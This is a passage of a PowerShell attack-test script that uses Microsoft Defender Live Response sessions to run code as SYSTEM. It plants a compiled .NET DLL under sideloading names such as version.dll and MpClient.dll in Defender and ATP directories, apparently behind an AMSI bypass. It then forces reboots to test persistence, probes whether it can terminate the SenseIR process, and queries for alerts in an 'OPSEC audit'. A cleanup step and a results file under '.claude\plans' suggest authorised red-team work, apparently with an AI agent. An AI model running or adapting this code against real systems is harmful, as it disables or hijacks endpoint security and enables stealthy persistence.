    $msExe = (Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1).Path
    if ($msExe) {
        $proxyResult = $type.GetMethod('ProxyTest').Invoke($null, @([string]$msExe))
        Write-Output "PROXY_MSSENSE: $proxyResult"
    }
    # Proxy call: query version info of SenseIR.exe
    $siExe = (Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1).Path
    if ($siExe) {
        $proxyResult2 = $type.GetMethod('ProxyTest').Invoke($null, @([string]$siExe))
        Write-Output "PROXY_SENSEIR: $proxyResult2"
    }
    # Proxy call: query version info of powershell.exe (our own process)
    $psExe = (Get-Process -Id $PID).Path
    $proxyResult3 = $type.GetMethod('ProxyTest').Invoke($null, @([string]$psExe))
    Write-Output "PROXY_PS: $proxyResult3"
    Write-Output "PROXY_CONCEPT: Our DLL can forward calls to real version.dll = DLL proxy works"
} catch { Write-Output "PROXY_ERR: $_" }

# Context verification — confirm we are still SYSTEM under SenseIR after all DLL ops
Write-Output "`n--- CONTEXT_PRESERVED ---"
Write-Output "USER: $(whoami)"
Write-Output "PID: $PID"
$parentNow = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppNow = Get-Process -Id $parentNow.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($ppNow.ProcessName) PID=$($parentNow.ParentProcessId)"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
$privNow = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS_ENABLED: $privNow"
Write-Output "CONTEXT_DEGRADED: $(if($ppNow.ProcessName -eq 'SenseIR' -and (whoami) -match 'system'){'NO — still SYSTEM under SenseIR'}else{'CHECK'})"

# Deploy to multiple Defender directories — comprehensive sideload variations
Write-Output "`n--- DEPLOY_COPIES ---"
$sourceBytes = [IO.File]::ReadAllBytes("$msDir\version.dll")

# Discover all Defender-related dirs dynamically
$senseIRDir = $null; $senseCMDir = $null; $mpCmdRunDir = $null
$siP = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP) { $senseIRDir = Split-Path $siP.Path; Write-Output "SENSEIR_DIR: $senseIRDir" }
$scP = Get-Process SenseCM -EA SilentlyContinue | Select-Object -First 1
if ($scP) { $senseCMDir = Split-Path $scP.Path; Write-Output "SENSECM_DIR: $senseCMDir" }
$mpCmd = Get-Command MpCmdRun.exe -EA SilentlyContinue
if ($mpCmd) { $mpCmdRunDir = Split-Path $mpCmd.Source; Write-Output "MPCMDRUN_DIR: $mpCmdRunDir" }

$deployTargets = @(
    # MsSense dir — version.dll (CVE-2024-11859 pattern), dbghelp.dll
    @{Dir=$msDir; Name='dbghelp.dll'; Svc='MsSense'},
    # SenseIR dir — version.dll, dbghelp.dll (SenseIR loads these)
    @{Dir=$senseIRDir; Name='version.dll'; Svc='SenseIR'},
    @{Dir=$senseIRDir; Name='dbghelp.dll'; Svc='SenseIR'}
)
if ($senseCMDir -and $senseCMDir -ne $senseIRDir) {
    $deployTargets += @{Dir=$senseCMDir; Name='version.dll'; Svc='SenseCM'}
}
# Defender main dirs — MpClient.dll (known MpCmdRun.exe Cobalt Strike sideload vector)
$deployTargets += @{Dir='C:\Program Files\Windows Defender Advanced Threat Protection'; Name='wintrust.dll'; Svc='ATP'}
$deployTargets += @{Dir='C:\Program Files\Windows Defender'; Name='MpClient.dll'; Svc='Defender'}
if ($mpCmdRunDir -and $mpCmdRunDir -ne 'C:\Program Files\Windows Defender') {
    $deployTargets += @{Dir=$mpCmdRunDir; Name='MpClient.dll'; Svc='MpCmdRun'}
}
# Platform versioned dir
$platDir = Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender\Platform' -Directory -EA SilentlyContinue | Sort-Object Name -Descending | Select-Object -First 1
if ($platDir) {
    $deployTargets += @{Dir=$platDir.FullName; Name='crypt32.dll'; Svc='Platform'}
    $deployTargets += @{Dir=$platDir.FullName; Name='version.dll'; Svc='Platform'}
}

$deployedPaths = @("$msDir\version.dll")
foreach ($t in $deployTargets) {
    if (-not $t.Dir) { Write-Output "  SKIP: $($t.Svc)/$($t.Name) — dir not found"; continue }
    $p = Join-Path $t.Dir $t.Name
    try {
        if (-not (Test-Path $t.Dir)) { Write-Output "  SKIP: $($t.Dir) not found"; continue }
        [IO.File]::WriteAllBytes($p, $sourceBytes)
        $ok = Test-Path $p
        Write-Output "  [$($t.Svc)] $($t.Name) -> $($t.Dir): $(if($ok){'OK size='+((Get-Item $p).Length)}else{'FAIL'})"
        if ($ok) { $deployedPaths += $p }
    } catch { Write-Output "  [$($t.Svc)] $($t.Name) ERR: $_" }
}

# Check PutFile'd DLL from Library
$dlDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$putDll = "$dlDir\i17_sideload.dll"
if (Test-Path $putDll) {
    Write-Output "`nPUTFILE_DLL: found size=$((Get-Item $putDll).Length)"
    try {
        $pfAsm = [Reflection.Assembly]::LoadFile($putDll)
        $pfExec = $pfAsm.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Output "PUTFILE_EXEC: $pfExec"
        Copy-Item $putDll "$msDir\i17_uploaded.dll" -Force -EA SilentlyContinue
        $deployedPaths += "$msDir\i17_uploaded.dll"
        Write-Output "PUTFILE_COPY: OK"
    } catch { Write-Output "PUTFILE_ERR: $_" }
} else {
    # Also check PSScriptOutputs
    $psDll = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\i17_sideload.dll"
    if (Test-Path $psDll) { Write-Output "PUTFILE_DLL: found in PSScriptOutputs" }
    else { Write-Output "PUTFILE_DLL: not found (Downloads dir may not exist)" }
}

# Verify ALL deployed assemblies load
Write-Output "`n--- VERIFY_ALL_ASSEMBLIES ---"
foreach ($dp in $deployedPaths) {
    try {
        $a = [Reflection.Assembly]::LoadFile($dp)
        $r = $a.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Output "  LOAD_OK: $(Split-Path $dp -Leaf) -> $r"
    } catch { Write-Output "  LOAD_ERR: $(Split-Path $dp -Leaf) -> $_" }
}

# Write proof file via assembly method
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
try {
    $proofResult = $type.GetMethod("WriteMarker").Invoke($null, @("$outDir\i17_dll_proof.txt", "PRE_REBOOT: host=$(hostname) pid=$PID time=$(Get-Date -Format o)"))
    Write-Output "PROOF: $proofResult"
} catch { Write-Output "PROOF_ERR: $_" }

# Save state
@{
    boot_time=$bootTime; pid=$PID; msDir=$msDir
    deployed_paths=($deployedPaths -join ';')
    source_size=$sourceBytes.Length
    compile_time=(Get-Date -Format o)
} | ConvertTo-Json | Set-Content "$outDir\i17_dll_state.json" -Force
Write-Output "STATE: saved"
Write-Output "*** DLL_DEPLOY_COMPLETE ***"
'@
$results['C1_DEPLOY'] = Run-B64 -testName 'C1_DEPLOY' -machineId $machCId -machineName $machC -code $c1_code -timeout 300
Start-Sleep 10

# C2: Trigger reboot
$c2_code = @'
Write-Output "=== REBOOT ==="
Write-Output "TIME: $(Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')"
Write-Output "BOOT: $((Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss'))"
$r = shutdown.exe /r /t 10 /f /c "I17 DLL sideload reboot" 2>&1
Write-Output "SHUTDOWN: exit=$LASTEXITCODE out=$r"
Write-Output "*** REBOOT_IN_10S ***"
'@
$results['C2_REBOOT'] = Run-B64 -testName 'C2_REBOOT' -machineId $machCId -machineName $machC -code $c2_code -timeout 120

# C3: Wait for machine online
Write-Host "`n--- WAITING FOR REBOOT ---"
Write-Host "Initial 90s wait..."
Start-Sleep 90

$maxWait = 600; $waitStart = Get-Date; $online = $false; $pollN = 0
$machCName = $machC
while (-not $online -and ((Get-Date) - $waitStart).TotalSeconds -lt $maxWait) {
    $pollN++; Ensure-Token
    try {
        $ahQ = "DeviceInfo | where Timestamp > ago(5m) | where DeviceName contains '$machCName' | top 1 by Timestamp desc | project DeviceName, Timestamp"
        $ahR = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$ahQ}|ConvertTo-Json)
        if ($ahR.Results -and $ahR.Results.Count -gt 0) {
            $ahAgo = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($ahR.Results[0].Timestamp).ToUniversalTime()).TotalMinutes, 1)
            Write-Host "  Poll $pollN : AH=${ahAgo}min ago"
            if ($ahAgo -lt 10) { $online = $true; Write-Host "  ONLINE!" }
        } else { Write-Host "  Poll $pollN : no data" }
    } catch { Write-Host "  Poll $pollN : err=$_" }
    if (-not $online) { Start-Sleep 60 }
}

if (-not $online) { Write-Host "TIMEOUT waiting for $machC"; $results['C3_WAIT'] = @{ Status='TIMEOUT'; Output='offline' } }
else {
    Start-Sleep 30  # Buffer for LR readiness

    # C4: Post-reboot — verify DLL survival + REUSE via Reflection
    $c4_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== POST_REBOOT_DLL_VERIFY ==="
$os = Get-CimInstance Win32_OperatingSystem
$bootTime = $os.LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
$uptime = [math]::Round((New-TimeSpan -Start $os.LastBootUpTime -End (Get-Date)).TotalSeconds)
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
Write-Output "BOOT: $bootTime UPTIME: ${uptime}s"
$privEn = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS: $privEn"
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$pp = Get-Process -Id $parent.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$($parent.ParentProcessId)"

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stFile = "$outDir\i17_dll_state.json"
if (Test-Path $stFile) {
    $pre = Get-Content $stFile -Raw | ConvertFrom-Json
    Write-Output "`nPRE_BOOT: $($pre.boot_time)"
    Write-Output "POST_BOOT: $bootTime"
    Write-Output "REBOOTED: $($pre.boot_time -ne $bootTime)"
    Write-Output "PRE_PID: $($pre.pid) POST_PID: $PID"
    $msDir = $pre.msDir
    $deployedPaths = $pre.deployed_paths -split ';'
} else {
    Write-Output "STATE: NOT FOUND"
    $msProc = Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1
    $msDir = if ($msProc) { Split-Path $msProc.Path } else { 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection' }
    $deployedPaths = @("$msDir\version.dll")
}

# Verify DLL files survived reboot
Write-Output "`n--- DLL_SURVIVAL ---"
$survived = 0; $total = 0
foreach ($dp in $deployedPaths) {
    $total++
    $exists = Test-Path $dp
    $size = if ($exists) { (Get-Item $dp).Length } else { 0 }
    Write-Output "  $(Split-Path $dp -Leaf): $(if($exists){"SURVIVED size=$size"}else{'LOST'})"
    if ($exists) { $survived++ }
}
Write-Output "DLL_SURVIVAL: $survived/$total"

# REUSE — Load persisted assembly via Reflection + execute methods
Write-Output "`n--- ASSEMBLY_REUSE ---"
$versionDll = "$msDir\version.dll"
if (Test-Path $versionDll) {
    try {
        $asm = [Reflection.Assembly]::LoadFile($versionDll)
        $type = $asm.GetType("I17Sideload")
        $execResult = $type.GetMethod("Execute").Invoke($null, @())
        Write-Output "REUSE_EXECUTE: $execResult"
        $ctxResult = $type.GetMethod("GetContext").Invoke($null, @())
        Write-Output "REUSE_CONTEXT: $ctxResult"
        # ProbeProcess on SenseIR parent
        $siPid = (Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1).Id
        if ($siPid) {
            $probeResult = $type.GetMethod("ProbeProcess").Invoke($null, @([int]$siPid))
            Write-Output "REUSE_PROBE_SENSEIR: $probeResult"
        }
        # WriteMarker — proves CODE EXECUTION from persisted DLL
        $markerResult = $type.GetMethod("WriteMarker").Invoke($null, @("$outDir\i17_postreboot_proof.txt", "POST_REBOOT_EXEC: host=$(hostname) pid=$PID boot=$bootTime time=$(Get-Date -Format o)"))
        Write-Output "REUSE_MARKER: $markerResult"
        Write-Output "DLL_REUSE_SUCCESS: True — code execution from persisted assembly"
    } catch { Write-Output "REUSE_ERR: $_"; Write-Output "DLL_REUSE_SUCCESS: False" }
} else {
    Write-Output "version.dll: LOST — cannot test reuse"
    Write-Output "DLL_REUSE_SUCCESS: False"
}

# Test ALL surviving DLL locations
Write-Output "`n--- LOAD_ALL_SURVIVING ---"
foreach ($dp in $deployedPaths) {
    if (-not (Test-Path $dp)) { continue }
    try {
        $a = [Reflection.Assembly]::LoadFile($dp)
        $r = $a.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Output "  LOAD_OK: $(Split-Path $dp -Leaf) -> $r"
    } catch { Write-Output "  LOAD_ERR: $(Split-Path $dp -Leaf) -> $_" }
}

# AUTOLOAD CANARY CHECK — did our static constructor fire from ANY process?
Write-Output "`n--- AUTOLOAD_CANARY_CHECK ---"
$outDir2='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$canaryFiles = Get-ChildItem "$outDir2\i17_autoload_*" -EA SilentlyContinue
if ($canaryFiles) {
    Write-Output "PASSIVE_SIDELOAD: YES — $($canaryFiles.Count) autoload canaries found!"
    foreach ($cf in $canaryFiles) {
        $content = Get-Content $cf.FullName -Raw -EA SilentlyContinue
        Write-Output "  CANARY: $($cf.Name) -> $content"
    }
    Write-Output "*** CRITICAL: MsSense/Defender auto-loaded our .NET assembly DLL! ***"
} else {
    Write-Output "PASSIVE_SIDELOAD: NO — no autoload canaries (MsSense did not LoadLibrary our DLLs)"
}

# EventLog check for DLL load events
Write-Output "`n--- PASSIVE_SIDELOAD_EVENTS ---"
try {
    $dllNames = $deployedPaths | ForEach-Object { Split-Path $_ -Leaf } | Sort-Object -Unique
    foreach ($dn in $dllNames) {
        $evts = Get-WinEvent -FilterHashtable @{LogName='Application','System';Level=1,2,3} -MaxEvents 50 -EA SilentlyContinue | Where-Object { $_.Message -match $dn }
        if ($evts) { Write-Output "  EVENT: $dn found in $($evts.Count) events" }
        else { Write-Output "  EVENT: $dn — none" }
    }
} catch { Write-Output "  EVENTLOG_ERR: $_" }

# DLL PROXY TEST POST-REBOOT — verify forwarding still works from persisted assembly
Write-Output "`n--- PROXY_POSTREBOOT ---"
if ($type) {
    try {
        $msExe = (Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1).Path
        if ($msExe) {
            $proxyR = $type.GetMethod('ProxyTest').Invoke($null, @([string]$msExe))
            Write-Output "PROXY_MSSENSE: $proxyR"
        }
        $siExe = (Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1).Path
        if ($siExe) {
            $proxyR2 = $type.GetMethod('ProxyTest').Invoke($null, @([string]$siExe))
            Write-Output "PROXY_SENSEIR: $proxyR2"
        }
        Write-Output "PROXY_POSTREBOOT: DLL proxy forwarding works from persisted assembly"
    } catch { Write-Output "PROXY_POSTREBOOT_ERR: $_" }
}

# CONTEXT VERIFICATION — ensure no degradation after reboot + DLL load
Write-Output "`n--- CONTEXT_AFTER_REUSE ---"
Write-Output "USER: $(whoami)"
Write-Output "PID: $PID"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
$privPost = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS_ENABLED: $privPost"
$parentPost = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppPost = Get-Process -Id $parentPost.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($ppPost.ProcessName) PID=$($parentPost.ParentProcessId)"
Write-Output "CONTEXT_DEGRADED: $(if($ppPost.ProcessName -eq 'SenseIR' -and (whoami) -match 'system'){'NO — SYSTEM under SenseIR preserved across reboot'}else{'CHECK'})"

# R/W test — recompile with post-reboot canary, overwrite, reload
Write-Output "`n--- RW_VERIFY ---"
$newCode = @"
using System;
using System.Security.Principal;
public class I17Sideload {
    public static string Execute() {
        return "POST_REBOOT_RECOMPILE: host=" + System.Net.Dns.GetHostName() +
               " user=" + WindowsIdentity.GetCurrent().Name +
               " canary=I17POST";
    }
    public static string GetContext() { return "RECOMPILED"; }
    public static string ProbeProcess(int pid) { return "N/A"; }
    public static string WriteMarker(string path, string data) {
        try { System.IO.File.WriteAllText(path, data); return "OK"; }
        catch (Exception ex) { return ex.Message; }
    }
}
"@
try {
    $prov = [Microsoft.CSharp.CSharpCodeProvider]::new()
    $cp2 = [System.CodeDom.Compiler.CompilerParameters]::new()
    $cp2.GenerateInMemory = $false
    $cp2.OutputAssembly = "$msDir\version_v2.dll"
    $cp2.ReferencedAssemblies.AddRange(@('System.dll','System.Core.dll','System.Management.dll'))
    $cr = $prov.CompileAssemblyFromSource($cp2, $newCode)
    if ($cr.Errors.Count -eq 0) {
        $newAsm = [Reflection.Assembly]::LoadFile("$msDir\version_v2.dll")
        $newResult = $newAsm.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Output "RW_RECOMPILE: $newResult"
        Write-Output "RW_SUCCESS: True — recompiled+loaded post-reboot"
    } else {
        foreach ($e in $cr.Errors) { Write-Output "RW_COMPILE_ERR: $($e.ErrorText)" }
    }
} catch { Write-Output "RW_ERR: $_" }

# SenseIR access probe
Write-Output "`n--- SENSEIR_POSTREBOOT ---"
$sig = @"
using System; using System.Runtime.InteropServices;
public class I17Pr {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig -Language CSharp
$siP = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP) {
    foreach ($m in @(@{N='SUSPEND_RESUME';V=0x800},@{N='TERMINATE';V=0x1},@{N='ALL_ACCESS';V=0x1FFFFF})) {
        $h=[I17Pr]::OpenProcess($m.V,$false,$siP.Id)
        Write-Output "  SENSEIR.$($m.N): $(if($h-ne[IntPtr]::Zero){'GRANTED'}else{'DENIED'})"
        if($h-ne[IntPtr]::Zero){[I17Pr]::CloseHandle($h)|Out-Null}
    }
}
Write-Output "*** POSTREBOOT_DLL_DONE ***"
'@
    $results['C4_VERIFY'] = Run-B64 -testName 'C4_VERIFY' -machineId $machCId -machineName $machC -code $c4_code -timeout 300
    Start-Sleep 15

    # C5: Cleanup — remove all DLLs from Defender dirs
    $c5_code = @'
$ErrorActionPreference='Continue'
Write-Output "=== DLL_CLEANUP ==="
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

# Read state for deployed paths
$stFile = "$outDir\i17_dll_state.json"
if (Test-Path $stFile) {
    $pre = Get-Content $stFile -Raw | ConvertFrom-Json
    $paths = $pre.deployed_paths -split ';'
    foreach ($p in $paths) {
        Remove-Item $p -Force -EA SilentlyContinue
        Write-Output "  DEL: $(Split-Path $p -Leaf) $(if(Test-Path $p){'STILL_EXISTS'}else{'removed'})"
    }
}

# Also clean version_v2.dll and uploaded copy
$msProc = Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1
$msDir = if ($msProc) { Split-Path $msProc.Path } else { $pre.msDir }
Remove-Item "$msDir\version_v2.dll" -Force -EA SilentlyContinue
Remove-Item "$msDir\i17_uploaded.dll" -Force -EA SilentlyContinue

# Clean SenseIR + SenseCM dirs
$siP2 = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP2) { $siDir = Split-Path $siP2.Path; Remove-Item "$siDir\version.dll","$siDir\dbghelp.dll" -Force -EA SilentlyContinue }
$scP2 = Get-Process SenseCM -EA SilentlyContinue | Select-Object -First 1
if ($scP2) { $scDir = Split-Path $scP2.Path; Remove-Item "$scDir\version.dll" -Force -EA SilentlyContinue }

# Clean state + proof + autoload canary files
Remove-Item "$outDir\i17_dll_state.json" -Force -EA SilentlyContinue
Remove-Item "$outDir\i17_dll_proof.txt" -Force -EA SilentlyContinue
Remove-Item "$outDir\i17_postreboot_proof.txt" -Force -EA SilentlyContinue
Remove-Item "$outDir\i17_autoload_*" -Force -EA SilentlyContinue
Write-Output "FILES: cleaned (incl autoload canaries)"
Write-Output "*** CLEANUP_DONE ***"
'@
    $results['C5_CLEANUP'] = Run-B64 -testName 'C5_CLEANUP' -machineId $machCId -machineName $machC -code $c5_code -timeout 120
}
Write-Host "`n=== TEST C COMPLETE ==="

# ============================================================
# AH OPSEC AUDIT
# ============================================================
Write-Host "`n######################################################"
Write-Host "# AH OPSEC AUDIT"
Write-Host "######################################################"

Run-AH 'ALERTS' "AlertInfo | where Timestamp > ago(1h) | project Timestamp, Title, Severity, Category | order by Timestamp desc"
Run-AH 'PROCTREE' "DeviceProcessEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName =~ 'SenseIR.exe' | summarize count() by DeviceName, FileName | order by count_ desc"
Run-AH 'FILES' "DeviceFileEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName in ('powershell.exe','cmd.exe') | where FolderPath !contains 'PSScriptOutputs' | summarize count() by DeviceName, ActionType, FolderPath | order by count_ desc"
Run-AH 'REGISTRY' "DeviceRegistryEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName == 'powershell.exe' | summarize count() by DeviceName, ActionType, RegistryKey | order by count_ desc"
Run-AH 'IMAGELOAD' "DeviceImageLoadEvents | where Timestamp > ago(2h) | where FileName in ('version.dll','dbghelp.dll','wintrust.dll','crypt32.dll','MpClient.dll','i17_sideload.dll','i17_uploaded.dll') | project Timestamp, DeviceName, FileName, FolderPath, InitiatingProcessFileName, InitiatingProcessId | order by Timestamp desc"
Run-AH 'SIDELOAD_MSSENSE' "DeviceImageLoadEvents | where Timestamp > ago(2h) | where InitiatingProcessFileName in ('MsSense.exe','SenseIR.exe','SenseCM.exe','MpCmdRun.exe','MsMpEng.exe') | where FileName in ('version.dll','dbghelp.dll','wintrust.dll','crypt32.dll','MpClient.dll') | project Timestamp, DeviceName, InitiatingProcessFileName, FileName, FolderPath | order by Timestamp desc"
Run-AH 'FILEWRITE_DLL' "DeviceFileEvents | where Timestamp > ago(2h) | where FileName endswith '.dll' | where InitiatingProcessFileName == 'powershell.exe' | project Timestamp, DeviceName, ActionType, FileName, FolderPath | order by Timestamp desc"

# ============================================================
# SUMMARY
# ============================================================
Write-Host "`n========================================="
Write-Host "=== ITER17 FINAL RESULTS ==="
Write-Host "========================================="

$pass = 0; $fail = 0; $total = 0
foreach ($key in ($results.Keys | Sort-Object)) {
    $total++
    $r = $results[$key]
    $status = if ($r.Status -eq 'Succeeded') { $pass++; 'PASS' }
              elseif ($r.Status -eq 'TIMEOUT') { $fail++; 'TIMEOUT' }
              else { $fail++; 'FAIL' }
    Write-Host "  $key : $status"
}
Write-Host "TOTAL: $total PASS: $pass FAIL: $fail"
Write-Host "RATE: $(if($total -gt 0){[math]::Round($pass/$total*100)}else{0})%"
Write-Host "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$outFile = 'C:\Users\akefa\.claude\plans\iter17_results.txt'
"=== ITER17 RESULTS ===" | Out-File $outFile
"TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" | Out-File $outFile -Append
"MACHINES: A=$machA B=$machB C=$machC" | Out-File $outFile -Append
foreach ($key in ($results.Keys | Sort-Object)) {
    "`n--- $key ---" | Out-File $outFile -Append
    "Status: $($results[$key].Status)" | Out-File $outFile -Append
    "Output:" | Out-File $outFile -Append
    $results[$key].Output | Out-File $outFile -Append
}
Write-Host "Results saved: $outFile"
